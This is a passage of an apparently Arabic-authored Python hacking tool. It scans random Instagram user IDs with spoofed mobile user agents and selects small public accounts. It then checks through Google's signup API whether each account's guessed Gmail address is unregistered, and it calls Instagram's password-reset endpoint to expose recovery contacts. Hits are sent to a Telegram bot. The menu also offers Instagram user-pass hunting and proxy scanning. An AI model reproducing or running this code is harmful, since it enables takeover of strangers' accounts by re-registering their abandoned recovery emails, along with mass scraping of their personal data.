    yy = 'azertyuiopmlkjhgfdsqwxcvbn'
    return ''.join(choice(yy) for _ in range(randrange(min_len, max_len)))

def f_tl() -> str:
    try:
        n1 = g_rand(6, 9)
        n2 = g_rand(3, 9)
        host = g_rand(15, 30)

        he3 = {
            "accept": "*/*",
            "accept-language": "ar-IQ,ar;q=0.9,en-IQ;q=0.8,en;q=0.7,en-US;q=0.6",
            "content-type": "application/x-www-form-urlencoded;charset=UTF-8",
            "google-accounts-xsrf": "1",
            "sec-ch-ua": '"Not)A;Brand";v="24", "Chromium";v="116"',
            "sec-ch-ua-arch": '""',
            "sec-ch-ua-bitness": '""',
            "sec-ch-ua-full-version": '"116.0.5845.72"',
            "sec-ch-ua-full-version-list": '"Not)A;Brand";v="24.0.0.0", "Chromium";v="116.0.5845.72"',
            "sec-ch-ua-mobile": "?1",
            "sec-ch-ua-model": '"ANY-LX2"',
            "sec-ch-ua-platform": '"Android"',
            "sec-ch-ua-platform-version": '"13.0.0"',
            "sec-ch-ua-wow64": "?0",
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-origin",
            "x-chrome-connected": "source=Chrome,eligible_for_consistency=true",
            "x-client-data": "CJjbygE=",
            "x-same-domain": "1",
            "Referrer-Policy": "strict-origin-when-cross-origin",
            'user-agent': str(generate_user_agent()),
        }

        session = requests.Session()
        res1 = session.get('https://accounts.google.com/signin/v2/usernamerecovery?flowName=GlifWebSignIn&flowEntry=ServiceLogin&hl=en-GB', headers=he3)
        match = re.search(r'data-initial-setup-data="%.@.null,null,null,null,null,null,null,null,null,&quot;(.*?)&quot;,null,null,null,&quot;(.*?)&', res1.text)
        if not match:
            return ""
        tok = match.group(2)

        cookies = {'__Host-GAPS': host}
        headers = {
            'authority': 'accounts.google.com',
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.9',
            'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
            'google-accounts-xsrf': '1',
            'origin': 'https://accounts.google.com',
            'referer': 'https://accounts.google.com/signup/v2/createaccount?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&parent_directed=true&theme=mn&ddm=0&flowName=GlifWebSignIn&flowEntry=SignUp',
            'user-agent': generate_user_agent(),
        }
        data = {
            'f.req': f'["{tok}","{n1}","{n2}","{n1}","{n2}",0,0,null,null,"web-glif-signup",0,null,1,[],1]',
            'deviceinfo': '[null,null,null,null,null,"NL",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,2,null,0,1,"",null,null,2,2]',
        }

        response = pp(
            'https://accounts.google.com/_/signup/validatepersonaldetails',
            cookies=cookies,
            headers=headers,
            data=data,
        )
        tl = str(response.text).split('",null,"')[1].split('"')[0]
        host = response.cookies.get_dict()['__Host-GAPS']

        try:
            os.remove('tl.txt')
        except:
            pass
        with open('tl.txt', 'a') as f:
            f.write(tl + '//' + host + '\n')
        return f'{tl}//{host}'
    except Exception as e:
        return ""

def g_tl() -> str:
    try:
        with open('tl.txt', 'r') as f:
            content = f.read().splitlines()[0]
            if content:
                return content
    except:
        pass
    return f_tl() or ""

def c_g(email: str) -> str:
    if '@' in email:
        email = str(email).split('@')[0]
    try:
        try:
            o = open('tl.txt', 'r').read().splitlines()[0]
        except:
            f_tl()
            o = open('tl.txt', 'r').read().splitlines()[0]

        tl, host = o.split('//')
        cookies = {'__Host-GAPS': host}
        headers = {
            'authority': 'accounts.google.com',
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.9',
            'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
            'google-accounts-xsrf': '1',
            'origin': 'https://accounts.google.com',
            'referer': f'https://accounts.google.com/signup/v2/createusername?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&parent_directed=true&theme=mn&ddm=0&flowName=GlifWebSignIn&flowEntry=SignUp&TL={tl}',
            'user-agent': generate_user_agent(),
        }
        params = {'TL': tl}
        data = f'continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&ddm=0&flowEntry=SignUp&service=mail&theme=mn&f.req=%5B%22TL%3A{tl}%22%2C%22{email}%22%2C0%2C0%2C1%2Cnull%2C0%2C5167%5D&azt=AFoagUUtRlvV928oS9O7F6eeI4dCO2r1ig%3A1712322460888&cookiesDisabled=false&deviceinfo=%5Bnull%2Cnull%2Cnull%2Cnull%2Cnull%2C%22NL%22%2Cnull%2Cnull%2Cnull%2C%22GlifWebSignIn%22%2Cnull%2C%5B%5D%2Cnull%2Cnull%2Cnull%2Cnull%2C2%2Cnull%2C0%2C1%2C%22%22%2Cnull%2Cnull%2C2%2C2%5D&gmscoreversion=undefined&flowName=GlifWebSignIn&'

        response = pp(
            'https://accounts.google.com/_/signup/usernameavailability',
            params=params,
            cookies=cookies,
            headers=headers,
            data=data,
        )

        if '"gf.uar",1' in str(response.text):
            return 'good'
        elif '"er",null,null,null,null,400' in str(response.text):
            f_tl()
            return c_g(email)
        else:
            return 'bad'
    except:
        return c_g(email)

def g_ua() -> str:
    devices = [
        {"brand": "samsung", "model": "SM-G973F", "device": "beyond1", "board": "exynos9820", "cpu": "exynos9820"},
        {"brand": "samsung", "model": "SM-A536B", "device": "a53x", "board": "s5e8825", "cpu": "exynos1280"},
        {"brand": "samsung", "model": "SM-S918B", "device": "dm1q", "board": "kalama", "cpu": "qcom"},
        {"brand": "Google", "model": "Pixel 6", "device": "raven", "board": "raven", "cpu": "gs101"},
        {"brand": "Google", "model": "Pixel 7", "device": "panther", "board": "panther", "cpu": "gs201"},
        {"brand": "Xiaomi", "model": "M2102J20SG", "device": "ares", "board": "mt6893", "cpu": "mtk"},
        {"brand": "Xiaomi", "model": "Redmi Note 10", "device": "sweet", "board": "sm6150", "cpu": "qcom"},
        {"brand": "OnePlus", "model": "ONEPLUS A6003", "device": "OnePlus6", "board": "sdm845", "cpu": "qcom"},
        {"brand": "OPPO", "model": "CPH2371", "device": "OP4F1F", "board": "mt6893", "cpu": "mtk"},
        {"brand": "HUAWEI", "model": "ELE-L29", "device": "HWELE", "board": "kirin980", "cpu": "hisilicon"},
    ]
    device = random.choice(devices)
    android_version = random.choice(["10", "11", "12", "13", "14"])
    api_level = {"10": "29", "11": "30", "12": "31", "13": "33", "14": "34"}[android_version]
    dpi = random.choice(["320", "360", "394", "411", "420", "440", "450", "480"])
    width = random.choice(["720", "1080", "1440"])
    height = random.choice(["1520", "1600", "2280", "2340", "2400", "2560", "3200"])
    instagram_ver = f"{random.randint(280, 340)}.0.0.{random.randint(10, 40)}.{random.randint(80, 150)}"
    locale = random.choice(["en_US", "en_GB", "ar_SA"])
    random_num = random.randint(300000000, 400000000)

    return (f"Instagram {instagram_ver} Android ({api_level}/{android_version}; "
            f"{dpi}dpi; {width}x{height}; {device['brand']}; {device['model']}; "
            f"{device['device']}; {device['board']}; {locale}; {random_num})")

def g_r(user: str) -> str:
    try:
        android_ua = g_ua()
        ig_did = str(uuid.uuid4()).upper()
        mid = base64.b64encode(uuid.uuid4().bytes).decode()[:32]

        headers = {
            'accept': '*/*',
            'accept-encoding': 'gzip, deflate, br, zstd',
            'accept-language': 'en-US,en;q=0.9,ar;q=0.8',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://www.instagram.com',
            'priority': 'u=1, i',
            'referer': 'https://www.instagram.com/accounts/password/reset/?source=fxcal',
            'sec-ch-prefers-color-scheme': 'dark',
            'sec-ch-ua': '"Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"',
            'sec-ch-ua-full-version-list': '"Chromium";v="148.0.7778.168", "Google Chrome";v="148.0.7778.168", "Not/A)Brand";v="99.0.0.0"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-model': '""',
            'sec-ch-ua-platform': '"Windows"',
            'sec-ch-ua-platform-version': '"19.0.0"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'user-agent': 'Mozilla/5.0 (iPad; CPU OS 17_5_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1',
            'x-asbd-id': '359341',
            'x-csrftoken': 'H1CoCux1VkR2aRz7WQsv8lGE95UVqIbM',
            'x-ig-app-id': '936619743392459',
            'x-ig-max-touch-points': '0',
            'x-ig-www-claim': 'hmac.AR3AqgCGaNYKiaGD2p6t-h92EOVCVTLghiUNPQi3RzQ-KVuI',
            'x-instagram-ajax': '1039957696',
            'x-requested-with': 'XMLHttpRequest',
        }

        r = httpx.Client(http2=True, headers=headers, timeout=20).post(
            "https://www.instagram.com/api/v1/web/accounts/account_recovery_send_ajax/",
            data={
                "email_or_username": user,
                'flow': 'fxcal',
                'jazoest': '22680',
            }
        ).text

        try:
            data = json.loads(r)
            if "message" in data:
                email_match = re.search(r'check\s+([^\s]+?)\s+for a link', data["message"])
                if email_match:
                    return email_match.group(1)
                else:
                    return "No Rest"
            elif "contact_point" in data:
                return data["contact_point"]
            else:
                return "No Rest"
        except:
            return "No Rest"

        return "No Rest"
    except:
        pass
    return "No Rest"

def g_i_insta(username: str, year: str, jj: str = "gmail.com") -> str:
    try:
        url = f"https://www.instagram.com/{username}/"
        headers = {
            "Host": "www.instagram.com",
            "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:149.0) Gecko/20100101 Firefox/149.0",
            "Accept": "*/*",
            "Accept-Language": "en-US,en;q=0.9",
            "X-Csrftoken": "LMkm23uLJ7sYpPsMGUDEpE",
            "X-Ig-App-Id": "936619743392459",
            "X-Asbd-Id": "359341",
            "X-Ig-Www-Claim": "0",
            "X-Requested-With": "XMLHttpRequest",
            "Referer": f"https://www.instagram.com/{username}/?__a=1",
        }
        cookies = {
            "csrftoken": "LMkm23uLJ7sYpPsMGUDEpE",
            "ig_did": "21D3196C-4ECC-458F-9151-64F03863854C",
        }
        try:
            clean_username = username.split("@")[0]
            api_url = "https://www.instagram.com/api/v1/users/web_profile_info/"
            params = {"username": clean_username}
            with httpx.Client(http2=True, timeout=30) as client:
                response = client.get(api_url, headers=headers, cookies=cookies, params=params)
                if response.status_code != 200:
                    return {
                        'username': username,
                        'email': email,
                        'url': url,
                        'rest': g_r(username)
                    }
                data = response.json()['data']['user']
                name = data.get('full_name', '')
                followers = data.get('edge_followed_by', {}).get('count', 0)
                following = data.get('edge_follow', {}).get('count', 0)
                posts = data.get('edge_owner_to_timeline_media', {}).get('count', 0)

                return f'''
{a36}═══════˛ 𝐀𝐫𝐀𝐬 .═══════{reset}
{a4}⌁ 𝐍𝐚𝐦𝐞       : {name}{reset}
{a4}⌁ 𝐔𝐬𝐞𝐫𝐧𝐚𝐦𝐞   : @{clean_username}{reset}
{a4}⌁ 𝐄𝐦𝐚𝐢𝐥     : {username}@{jj}{reset}
{a4}⌁ 𝐅𝐨𝐥𝐥𝐨𝐰𝐞𝐫𝐬 : {followers}{reset}
{a4}⌁ 𝐅𝐨𝐥𝐥𝐨𝐰𝐢𝐧𝐠 : {following}{reset}
{a4}⌁ 𝐏𝐨𝐬𝐭𝐬     : {posts}{reset}
{a4}⌁ 𝐃𝐚𝐭𝐞       : {year}{reset}
{a4}⌁ 𝐋𝐢𝐧𝐤       : https://www.instagram.com/{clean_username}/{reset}
{a4}⌁ 𝐑𝐞𝐬𝐭       : {g_r(clean_username)}{reset}
{a4}⌁ 𝐁𝐲        : @W4_M4 ¦ ArAs
{a4}⌁ 𝐂𝐡        : @pytho2n
{a36}═══════˛ 𝐀𝐫𝐀𝐬 .═══════{reset}
    '''
        except:
            pass
            return f'''
{a36}═══════˛ 𝐀𝐫𝐀𝐬 .═══════{reset}
{a4}⌁ 𝐔𝐬𝐞𝐫𝐧𝐚𝐦𝐞   : @{clean_username}{reset}
{a4}⌁ 𝐄𝐦𝐚𝐢𝐥     : {clean_username}@{jj}{reset}
{a4}⌁ 𝐋𝐢𝐧𝐤       : https://www.instagram.com/{username}/{reset}
{a4}⌁ 𝐑𝐞𝐬𝐭       : {g_r(clean_username)}{reset}
{a4}⌁ 𝐁𝐲        : @W4_M4 ¦ ArAs
{a4}⌁ 𝐂𝐡        : @pytho2n
{a36}═══════˛ 𝐀𝐫𝐀𝐬 .═══════{reset}
        '''
    except:
        pass

def s_t(text: str) -> bool:
    def _send():
        try:
            requests.get(f"https://api.telegram.org/bot{t}/sendMessage?chat_id={i}&text={text}", timeout=3)
        except:
            pass
    Thread(target=_send).start()
    return True

def u_s(h: int = 0, bad_insta: int = 0, bad_email: int = 0, chk: int = 0):
    global hits_insta, bads_instagram_insta, bads_email_insta, checked_insta
    with lock_insta:
        hits_insta += h
        bads_instagram_insta += bad_insta
        bads_email_insta += bad_email
        checked_insta += chk

def d_s(email: str = ""):
    global current_email_insta
    current_email_insta = email
    os.system('cls' if os.name == 'nt' else 'clear')
    aras1.arasTik()
    print(f"""
{a36}═══════˛ 𝐀𝐫𝐀𝐬 .═══════{reset}
{a4}⌁ 𝐇𝐢𝐭𝐬       : {hits_insta}{reset}
{a4}⌁ 𝐁𝐚𝐝        : {bads_instagram_insta}{reset}
{a4}⌁ 𝐄𝐦𝐚𝐢𝐥 𝐍𝐨𝐭 : {bads_email_insta}{reset}
{a4}⌁ 𝐂𝐡𝐞𝐜𝐤𝐞𝐝   : {checked_insta}{reset}
{a4}⌁ 𝐄𝐦𝐚𝐢𝐥     : {email}{reset}
{a4}⌁ 𝐁𝐲        : @W4_M4 ¦ ArAs
{a4}⌁ 𝐂𝐡        : @pytho2n
{a36}═══════˛ 𝐀𝐫𝐀𝐬 .═══════{reset}
""")

def h_v(email: str):
    global hits_insta
    try:
        if 'good' == c_g(email):
            username, jj = email.split('@')
            u_s(hits=1)

            if hits_insta % 10 == 0 and os.path.exists("tl.txt"):
                os.remove("tl.txt")

            msg = g_i_insta(username, year_val_insta, jj)

            with open('hits1.txt', 'a', encoding='utf-8') as ff:
                ff.write(f'{msg}\n')

            s_t(msg)

        else:
            u_s(bad_email=1)
    except:
        u_s(bad_email=1)

def p_e(email: str):
    try:
        csrftoken = hashlib.md5(str(time.time()).encode()).hexdigest()
        android_ua = g_ua()
        ua = generate_user_agent()
        pp_choice = choice('00')

        u_s(chk=1)
        d_s(email)

        if pp_choice == '0':
            headers = {
                'accept': '*/*',
                'accept-language': 'en-US,en;q=0.9',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': 'https://www.instagram.com',
                'referer': 'https://www.instagram.com/accounts/signup/email/',
                'user-agent': ua,
                'x-csrftoken': csrftoken
            }
            client = httpx.Client(http2=True, timeout=10, limits=httpx.Limits(max_connections=100))
            response = client.post(
                "https://i.instagram.com/api/v1/users/check_email/",
                data=f"email={email}",
                headers={'User-Agent': android_ua, 'content-type': "application/x-www-form-urlencoded; charset=UTF-8"}
            )
            client.close()
            if 'email_is_taken' in str(response.text):
                h_v(email)
            else:
                u_s(bad_insta=1)
        elif pp_choice == '1':
            headers = {
                'accept': '*/*',
                'accept-language': 'en-US,en;q=0.9',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': 'https://www.instagram.com',
                'referer': 'https://www.instagram.com/?lang=en-US&hl=en-gb',
                'user-agent': ua,
                'x-csrftoken': csrftoken,
            }
            data = {'username': email.split('@')[0]}
            response = requests.post('https://www.instagram.com/api/v1/web/accounts/login/ajax/', headers=headers, data=data, timeout=10).text
            if '"user":true' in response:
                h_v(email)
            else:
                u_s(bad_insta=1)

    except:
        u_s(bad_insta=1)

def r_id() -> str:
    global ids_set_insta, uid1_val_insta, uid2_val_insta, scan_count_insta
    while True:
        Id = str(random.randrange(uid1_val_insta, uid2_val_insta))
        if Id not in ids_set_insta:
            ids_set_insta.add(Id)
            scan_count_insta += 1
            return Id

def scan_instagram_ids():
    global scan_count_insta
    while running_insta:
        try:
            rnd = str(random.randint(150, 999))
            user_agent_str = (
                "Instagram 311.0.0.32.118 Android ("
                + random.choice(["23/6.0", "24/7.0", "25/7.1.1", "26/8.0", "27/8.1", "28/9.0"])
                + "; "
                + str(random.randint(100, 1300))
                + "dpi; "
                + str(random.randint(200, 2000))
                + "x"
                + str(random.randint(200, 2000))
                + "; "
                + random.choice(["SAMSUNG", "HUAWEI", "LGE/lge", "HTC", "ASUS", "ZTE", "ONEPLUS", "XIAOMI", "OPPO", "VIVO", "SONY", "REALME", "INFINIX"])
                + "; SM-T"
                + rnd
                + "; SM-T"
                + rnd
                + "; qcom; en_US; 545986"
                + str(random.randint(111, 999))
                + ")"
            )

            user_id = r_id()
            lsd_token = ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=32))

            request_headers = {
                'accept': '*/*',
                'accept-language': 'en,en-US;q=0.9',
                'content-type': 'application/x-www-form-urlencoded',
                'dnt': '1',
                'origin': 'https://www.instagram.com',
                'priority': 'u=1, i',
                'referer': 'https://www.instagram.com/cristiano/following/',
                'user-agent': user_agent_str,
                'x-fb-friendly-name': 'PolarisUserHoverCardContentV2Query',
                'x-fb-lsd': lsd_token,
            }

            request_data = {
                'lsd': lsd_token,
                'fb_api_caller_class': 'RelayModern',
                'fb_api_req_friendly_name': 'PolarisUserHoverCardContentV2Query',
                'variables': f'{{"userID":"{user_id}","username":"cristiano"}}',
                'server_timestamps': 'true',
                'doc_id': '7666785636679494',
            }

            response = requests.post('https://www.instagram.com/api/graphql', headers=request_headers, data=request_data)
            response_json = response.json()

            user_info = response_json.get('data', {}).get('user', {})
            if not user_info:
                continue

            username = user_info.get('username', '')
            follower_count = user_info.get('follower_count', 0)
            is_private = user_info.get('is_private', True)

            if (not username or username in found_usernames_insta or
                    any(x in username for x in ["_"]) or len(username) < 9 or
                    is_private or follower_count > 60):
                continue

            found_usernames_insta.add(username)
            email = f'{username}@gmail.com'
            p_e(email)

        except:
            continue

def s_c(uid1: int, uid2: int, num_threads: int = 50):
    global uid1_val_insta, uid2_val_insta, running_insta
    uid1_val_insta = uid1
    uid2_val_insta = uid2
    running_insta = True
    for _ in range(num_threads):
        Thread(target=scan_instagram_ids).start()

def A13rAs():
    global year_val_insta, running_insta, hits_insta, bads_instagram_insta, bads_email_insta, checked_insta, scan_count_insta
    os.system('cls' if os.name == 'nt' else 'clear')
    aras1.arasTik()
    print(f"""
{G10}[{G5}1{G10}] {G12}➜ 𝟐𝟎𝟏𝟏 - 𝟐𝟎𝟏𝟓
{G10}[{G5}2{G10}] {G12}➜ 𝟐𝟎𝟏𝟔 - 𝟐𝟎𝟏𝟖
{G10}[{G5}3{G10}] {G12}➜ 𝟐𝟎𝟏𝟗 - 𝟐𝟎𝟐𝟑
{G10}[{G5}4{G10}] {G12}➜ 𝟐𝟎𝟐𝟒 - 𝟐𝟎𝟐𝟔
{G10}[{G5}5{G10}] {G12}➜ 𝐀𝐋𝐋 𝐘𝐄𝐀𝐑𝐒 {G10}( جـمـيـع سـنوات )   
""")
    ch = input(f' -{G5}𝐂𝐡𝐨𝐨𝐬𝐞{G5}:   ' + str(G4)).strip()
    os.system('cls' if os.name == 'nt' else 'clear')
    

    time.sleep(1)
    
    year_map = {
        "1": "2011-2015",
        "2": "2016-2018",
        "3": "2019-2023",
        "4": "2024-2026",
        "5": "All Years"
    }
    
    uid_ranges = {
        "1": [(220468786, 259736186), (310438486, 495999999), (1219010000, 1429010000)],
        "2": [(1700000000, 2400000000), (3313668786, 3713668786)],
        "3": [(5398785217, 5999785217), (7497939245, 8597939245)],
        "4": [(11254029834, 21254029834), (40064475395, 43464475395)],
    }
    

    
    if ch == '5':
        f_tl()
        time.sleep(0.2)
        year_val_insta = "All Years"

        time.sleep(1)
        for key in uid_ranges:
            for uid1, uid2 in uid_ranges[key]:
                s_c(uid1, uid2)
        while running_insta:
            d_s()
            time.sleep(2)
    elif ch in uid_ranges:
        f_tl()
        time.sleep(0.2)
        year_val_insta = year_map.get(ch, "2020")

        time.sleep(1)
        for uid1, uid2 in uid_ranges[ch]:
            s_c(uid1, uid2)
        while running_insta:
            d_s()
            time.sleep(2)
    else:
        print(f"{G2}- خيار غير صحيح{reset}")
        time.sleep(2)

def A14rAs():
    global running_insta
    os.system('cls' if os.name == 'nt' else 'clear')
    aras1.arasTik()
    path = input(f' {G5}Enter path File {G5}: ' + str(G9)).strip()
    try:
        with open(path, 'r', encoding='utf-8') as f:
            lines = [l.strip() for l in f if l.strip()]

        time.sleep(1)
        running_insta = True
        for line in lines:
            if ':' in line:
                u, p = line.split(':', 1)
                p_e(u.strip())
            else:
                p_e(line.strip())
        while running_insta:
            d_s()
            time.sleep(2)
    except:
        print(f" {G2}File Error{G9}")
        time.sleep(2)




def A1rAs(): snapchat_info()
def A2rAs(): snapchat_story_download()
def A3rAs(): snapchat_send_to_telegram()
def A4rAs(): youtube_info()
def A5rAs(): youtube_download()
def A6rAs(): tiktok_info()
def A7rAs(): tiktok_download()
def A8rAs(): instagram_info()
def A9rAs(): insta_user_pass_menu()
def A10rAs(): proxy_scanner()
def A11rAs(): single_proxy_check()
def A12rAs(): file_proxy_check()

aras1.arasTik()
print(f"""
{G10}[{G5}1{G10}] {G12}𝐒𝐧𝐚𝐩𝐜𝐡𝐚𝐭 𝐈𝐧𝐟𝐨       {G10}( معلومات سناب شات )
{G10}[{G5}2{G10}] {G12}𝐒𝐧𝐚𝐩𝐜𝐡𝐚𝐭 𝐒𝐭𝐨𝐫𝐲     {G10}( تحميل قصة سناب )
{G10}[{G5}3{G10}] {G12}𝐒𝐧𝐚𝐩𝐜𝐡𝐚𝐭 𝐓𝐨 𝐓𝐞𝐥𝐞   {G10}( ارسال معلومات سناب للتيليجرام )
- - - - - - - - - - - - - -
{G10}[{G5}4{G10}] {G12}𝐘𝐨𝐮𝐓𝐮𝐛𝐞 𝐈𝐧𝐟𝐨       {G10}( معلومات يوتيوب)
{G10}[{G5}5{G10}] {G12}𝐘𝐨𝐮𝐓𝐮𝐛𝐞 𝐃𝐨𝐰𝐧𝐥𝐨𝐚𝐝   {G10}( تحميل مقطع يوتيوب)
- - - - - - - - - - - - - -
{G10}[{G5}6{G10}] {G12}𝐓𝐢𝐤𝐓𝐨𝐤 𝐈𝐧𝐟𝐨       {G10}( معلومات تيك توك )
{G10}[{G5}7{G10}] {G12}𝐓𝐢𝐤𝐓𝐨𝐤 𝐃𝐨𝐰𝐧𝐥𝐨𝐚𝐝   {G10}( تحميل مقاطع تيك بدون علامة مائية )
- - - - - - - - - - - - - -
{G10}[{G5}8{G10}] {G12}𝐈𝐧𝐬𝐭𝐚𝐠𝐫𝐚𝐦 𝐈𝐧𝐟𝐨   {G10}( معلومات انستا )
{G10}[{G5}9{G10}] {G12}𝐈𝐧𝐬𝐭𝐚𝐠𝐫𝐚𝐦 𝐔𝐬𝐞𝐫-𝐏𝐚𝐬𝐬 {G10}( صيد انستا يوزر باس )
- - - - - - - - - - - - - -
{G10}[{G5}10{G10}] {G12}𝐏𝐫𝐨𝐱𝐲 𝐒𝐜𝐚𝐧𝐧𝐞𝐫   {G10}( صيد بروكسيات )
{G10}[{G5}11{G10}] {G12}𝐒𝐢𝐧𝐠𝐥𝐞 𝐏𝐫𝐨𝐱𝐲   {G10}( فحص بروكسي واحد )
{G10}[{G5}12{G10}] {G12}𝐅𝐢𝐥𝐞 𝐏𝐫𝐨𝐱𝐲     {G10}( فحص بروكسيات من ملف )
- - - - - - - - - - - - - -
{G10}[{G5}13{G10}] {G12}𝐀𝐫𝐀𝐬 𝐈𝐧𝐬𝐭𝐚 {G10}( صيد متاحات انستا )
{G10}[{G5}14{G10}] {G12}𝐋𝐈𝐒𝐓 {G10}( من مسار لسته )
- - - - - - - - - - - - - -
الـمـبـرمـج : اراس ¦ ArAs ¦ @W4_M4
""")

ARASCH = input(f' {G6}({G6}•{G6}) {G6}𝐂𝐡𝐨𝐨𝐬𝐞{G6}:   ' + str(G5)).strip()

if ARASCH == '1':
    A1rAs()
elif ARASCH == '2':
    A2rAs()
elif ARASCH == '3':
    A3rAs()
elif ARASCH == '4':
    A4rAs()
elif ARASCH == '5':
    A5rAs()
elif ARASCH == '6':
    A6rAs()
elif ARASCH == '7':
    A7rAs()
elif ARASCH == '8':
    A8rAs()
elif ARASCH == '9':
    A9rAs()
elif ARASCH == '10':
    A10rAs()
elif ARASCH == '11':
    A11rAs()
elif ARASCH == '12':
    A12rAs()
elif ARASCH == '13':
    A13rAs()
elif ARASCH == '14':
    A14rAs()
else:
    time.sleep(2)
